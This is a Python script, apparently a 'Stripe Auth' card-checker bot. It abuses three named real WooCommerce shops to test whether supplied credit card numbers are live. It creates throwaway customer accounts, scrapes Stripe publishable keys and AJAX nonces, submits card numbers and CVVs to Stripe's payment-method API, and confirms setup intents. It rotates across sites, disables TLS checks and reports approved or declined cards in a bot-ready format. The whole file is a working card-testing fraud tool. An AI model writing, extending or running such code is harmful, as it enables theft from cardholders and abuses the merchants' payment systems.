#!/usr/bin/env python3
"""
stripe_auth_checker.py — Stripe Auth (CCN) WooCommerce setup-intent flow.
Sites: radio-tecs.com, africancreationsbaskets.com, shop.hi-way.co.uk
Bot-compatible: check(card) → {outcome, status, code, message, card, amount, raw_response}
"""
import re
import json
import random
import time
import requests

try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass


# (site_url, account_path)
STRIPE_AUTH_SITES = [
    ("https://radio-tecs.com", "/my-account-2/"),
    ("https://africancreationsbaskets.com", "/my-account/"),
    ("https://shop.hi-way.co.uk", "/my-account/"),
]

FALLBACK_PK = "pk_live_51JRJFgJNjZL6EJkQHeYkzBEpfeXNg9qADJwvdvXWpA3a2Dzl6TXIQwOLC3dyb56lGKSPNm8a0nTL8PlqFrHejIop00DUXcrpCK"
UA = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36"


# ══════════════════════════════════════════════════════════════════════
# HELPERS
# ══════════════════════════════════════════════════════════════════════
def _mask(card):
    s = re.sub(r"\D", "", (card or "").split("|")[0])
    if len(s) < 10:
        return "*" * len(s)
    return s[:6] + "*" * (len(s) - 10) + s[-4:]


def _parse_card(raw):
    parts = raw.strip().split("|")
    if len(parts) != 4:
        raise ValueError("format: cc|mm|yy|cvv")
    cc, mm, yy, cvv = [p.strip() for p in parts]
    cc = re.sub(r"\D", "", cc)
    mm = mm.zfill(2)
    if len(yy) == 2:
        yy = "20" + yy
    if not cc.isdigit() or not mm.isdigit() or not yy.isdigit() or not cvv.isdigit():
        raise ValueError("invalid card fields")
    return cc, mm, yy, cvv


def _get_between(s, start, end):
    try:
        i = s.index(start) + len(start)
        j = s.index(end, i)
        return s[i:j]
    except ValueError:
        return None


def _scrape_pk(html):
    """Try to scrape stripe pk_live from page."""
    patterns = [
        r'"key":"(pk_live_[a-zA-Z0-9]+)"',
        r'key":"(pk_live_[a-zA-Z0-9]+)"',
        r'stripe_key":"(pk_live_[a-zA-Z0-9]+)"',
        r'(pk_live_[a-zA-Z0-9]{40,})',
    ]
    for pat in patterns:
        m = re.search(pat, html)
        if m:
            if "(" in pat:
                return m.group(1)
            return m.group(1)
    return None


# ══════════════════════════════════════════════════════════════════════
# MAIN FLOW — per site
# ══════════════════════════════════════════════════════════════════════
def _flow(card_tuple, site_url, account_path):
    cc, mm, yy, cvv = card_tuple
    card_str = f"{cc}|{mm}|{yy}|{cvv}"
    s = requests.Session()
    s.verify = False
    s.headers.update({
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "accept-language": "en-IN,en;q=0.9",
        "user-agent": UA,
    })

    base = site_url.rstrip("/")
    account_url = base + account_path

    # ─── 1. Load account page ───
    try:
        r = s.get(account_url, timeout=20)
    except Exception as e:
        return {"outcome": "error", "status": "ERROR", "code": "SITE_FETCH",
                "message": f"site fetch: {str(e)[:100]}", "card": _mask(card_str),
                "amount": "$1.00", "raw_response": {}}

    # ─── 2. Register account (best-effort) ───
    reg_nonce = _get_between(r.text, 'id="woocommerce-register-nonce" name="woocommerce-register-nonce" value="', '"')
    if not reg_nonce:
        reg_nonce = _get_between(r.text, 'name="woocommerce-register-nonce" value="', '"')

    if reg_nonce:
        user = f"user{random.randint(100000, 999999)}"
        email = f"{user}@gmail.com"
        reg_data = {
            "username": user,
            "email": email,
            "woocommerce-register-nonce": reg_nonce,
            "_wp_http_referer": account_path,
            "register": "Register",
        }
        try:
            s.post(account_url, data=reg_data, timeout=20)
        except Exception:
            pass

    # ─── 3. Get add-payment-method page ───
    add_url = base + account_path.rstrip("/") + "/add-payment-method/"
    try:
        r = s.get(add_url, timeout=20)
    except Exception as e:
        return {"outcome": "error", "status": "ERROR", "code": "ADD_PM_FETCH",
                "message": f"add-pm fetch: {str(e)[:100]}", "card": _mask(card_str),
                "amount": "$1.00", "raw_response": {}}

    html = r.text

    # ─── 4. Scrape pk + ajax nonce ───
    pk = _scrape_pk(html) or FALLBACK_PK
    pnonce = _get_between(html, '"createAndConfirmSetupIntentNonce":"', '"')
    if not pnonce:
        pnonce = _get_between(html, 'createAndConfirmSetupIntentNonce":"', '"')

    if not pnonce:
        return {"outcome": "error", "status": "ERROR", "code": "NO_NONCE",
                "message": "createAndConfirmSetupIntentNonce not found",
                "card": _mask(card_str), "amount": "$1.00", "raw_response": {}}

    # ─── 5. Create Stripe payment_method ───
    pm_headers = {
        "accept": "application/json",
        "accept-language": "en-IN,en;q=0.9",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://js.stripe.com",
        "referer": "https://js.stripe.com/",
        "user-agent": UA,
    }
    pm_data = {
        "type": "card",
        "card[number]": cc,
        "card[cvc]": cvv,
        "card[exp_year]": yy,
        "card[exp_month]": mm,
        "allow_redisplay": "unspecified",
        "billing_details[address][country]": "US",
        "payment_user_agent": "stripe.js/e837b000d9; stripe-js-v3/e837b000d9; payment-element; deferred-intent",
        "referrer": site_url,
        "key": pk,
        "_stripe_version": "2024-06-20",
    }

    try:
        r = requests.post("https://api.stripe.com/v1/payment_methods",
                          headers=pm_headers, data=pm_data, timeout=25, verify=False)
        if r.status_code != 200:
            return {"outcome": "declined", "status": "DECLINED", "code": "PM_FAIL",
                    "message": f"stripe pm HTTP {r.status_code}",
                    "card": _mask(card_str), "amount": "$1.00",
                    "raw_response": {"status": "DECLINED", "message": f"HTTP {r.status_code}"}}
        pm_json = r.json()
        if pm_json.get("error"):
            err = pm_json["error"]
            code = err.get("code", "stripe_error")
            msg = err.get("message", "declined")
            return {"outcome": "declined", "status": "DECLINED", "code": code,
                    "message": f"{code}: {msg}"[:120], "card": _mask(card_str),
                    "amount": "$1.00",
                    "raw_response": {"status": "DECLINED", "message": msg[:80]}}
        pm_id = pm_json.get("id")
        if not pm_id:
            return {"outcome": "error", "status": "ERROR", "code": "NO_PM_ID",
                    "message": "no payment_method id", "card": _mask(card_str),
                    "amount": "$1.00", "raw_response": {}}
    except Exception as e:
        return {"outcome": "error", "status": "ERROR", "code": "PM_EXC",
                "message": f"stripe pm exc: {str(e)[:100]}", "card": _mask(card_str),
                "amount": "$1.00", "raw_response": {}}

    # ─── 6. Confirm setup intent via WooCommerce AJAX ───
    ajax_headers = {
        "accept": "*/*",
        "accept-language": "en-IN,en;q=0.9",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "origin": site_url,
        "referer": add_url,
        "user-agent": UA,
        "x-requested-with": "XMLHttpRequest",
    }
    ajax_data = {
        "action": "wc_stripe_create_and_confirm_setup_intent",
        "is_woopay_preflight_check": "0",
        "payment_method": pm_id,
        "wc-stripe-payment-method": pm_id,
        "wc-stripe-payment-type": "card",
        "_ajax_nonce": pnonce,
    }

    try:
        r = s.post(base + "/wp-admin/admin-ajax.php",
                   headers=ajax_headers, data=ajax_data, timeout=25)
        text = r.text or ""
        try:
            j = r.json()
        except Exception:
            j = None

        if j and j.get("success"):
            return {"outcome": "approved", "status": "APPROVED", "code": "APPROVED",
                    "message": "Setup intent success — card live",
                    "card": _mask(card_str), "amount": "$1.00",
                    "raw_response": {"status": "APPROVED", "message": "setup success"}}

        if j and not j.get("success"):
            err_data = j.get("data", {})
            if isinstance(err_data, dict) and "error" in err_data:
                err = err_data["error"]
                msg = err.get("message", "declined")
                code = err.get("code", "declined")
                return {"outcome": "declined", "status": "DECLINED", "code": code,
                        "message": f"{code}: {msg}"[:120], "card": _mask(card_str),
                        "amount": "$1.00",
                        "raw_response": {"status": "DECLINED", "message": msg[:80]}}
            return {"outcome": "declined", "status": "DECLINED", "code": "DECLINED",
                    "message": str(err_data)[:120], "card": _mask(card_str),
                    "amount": "$1.00",
                    "raw_response": {"status": "DECLINED", "message": str(err_data)[:80]}}

        if text.strip() == "0":
            return {"outcome": "declined", "status": "DECLINED", "code": "NONCE_FAIL",
                    "message": "ajax nonce failed", "card": _mask(card_str),
                    "amount": "$1.00",
                    "raw_response": {"status": "DECLINED", "message": "nonce failed"}}

        if "error" in text.lower():
            return {"outcome": "declined", "status": "DECLINED", "code": "AJAX_ERROR",
                    "message": text[:120], "card": _mask(card_str),
                    "amount": "$1.00",
                    "raw_response": {"status": "DECLINED", "message": text[:80]}}

        return {"outcome": "declined", "status": "DECLINED", "code": "UNKNOWN",
                "message": f"unknown: {text[:100]}", "card": _mask(card_str),
                "amount": "$1.00",
                "raw_response": {"status": "DECLINED", "message": text[:80]}}
    except Exception as e:
        return {"outcome": "error", "status": "ERROR", "code": "AJAX_EXC",
                "message": f"ajax exc: {str(e)[:100]}", "card": _mask(card_str),
                "amount": "$1.00", "raw_response": {}}


# ══════════════════════════════════════════════════════════════════════
# BOT CHECK — multi-site fallback
# ══════════════════════════════════════════════════════════════════════
def check(card, site_url=None, proxy=None):
    t0 = time.time()
    try:
        c = _parse_card(card) if isinstance(card, str) else card
    except ValueError as e:
        return {"outcome": "error", "status": "ERROR", "code": "BAD_CARD",
                "message": str(e),
                "card": _mask(card if isinstance(card, str) else ""),
                "amount": "$1.00", "raw_response": {},
                "elapsed": round(time.time() - t0, 2)}

    # Specific site only
    if site_url:
        matching = [(u, p) for u, p in STRIPE_AUTH_SITES if u.rstrip("/") == site_url.rstrip("/")]
        sites_to_try = matching if matching else [(site_url, "/my-account/")]
    else:
        sites_to_try = list(STRIPE_AUTH_SITES)

    # Shuffle so we try different site each time
    sites_to_try = random.sample(sites_to_try, len(sites_to_try))

    last_error = None
    for site, path in sites_to_try:
        result = _flow(c, site, path)
        result["elapsed"] = round(time.time() - t0, 2)
        result["site"] = site

        # Retry next site only if this was an infrastructure/site-level error
        msg_low = result.get("message", "").lower()
        if result["outcome"] == "error" and (
            "site fetch" in msg_low or "add-pm" in msg_low or
            "nonce" in msg_low or "stripe pm exc" in msg_low or
            "ajax exc" in msg_low
        ):
            last_error = result
            continue

        return result

    if last_error:
        return last_error

    return {"outcome": "error", "status": "ERROR", "code": "NO_SITES",
            "message": "all sites failed", "card": _mask("|".join(c)),
            "amount": "$1.00", "raw_response": {},
            "elapsed": round(time.time() - t0, 2)}


# ══════════════════════════════════════════════════════════════════════
# CLI
# ══════════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    import sys
    args = sys.argv[1:]
    card = None
    site = None
    for i, a in enumerate(args):
        if a == "--site" and i + 1 < len(args):
            site = args[i + 1]
        elif not card and not a.startswith("--"):
            card = a

    print("=" * 60)
    print(f"  Stripe Auth (CCN) — {len(STRIPE_AUTH_SITES)} sites")
    print("=" * 60)

    if not card:
        try:
            card = input("Card (cc|mm|yy|cvv): ").strip()
        except (EOFError, KeyboardInterrupt):
            sys.exit(1)

    print(f"[*] card: {_mask(card)}")
    if site:
        print(f"[*] site: {site}")
    print()

    result = check(card, site_url=site)

    print("=" * 60)
    print("  RESULT")
    print("=" * 60)
    print(f"  Card    : {result.get('card')}")
    print(f"  Status  : {result.get('status')}")
    print(f"  Message : {result.get('message')}")
    print(f"  Site    : {result.get('site', '-')}")
    print(f"  Amount  : {result.get('amount')}")
    print(f"  Time    : {result.get('elapsed')}s")
    print("=" * 60)

    sys.exit(0 if result.get("outcome") in ("charged", "approved") else 1)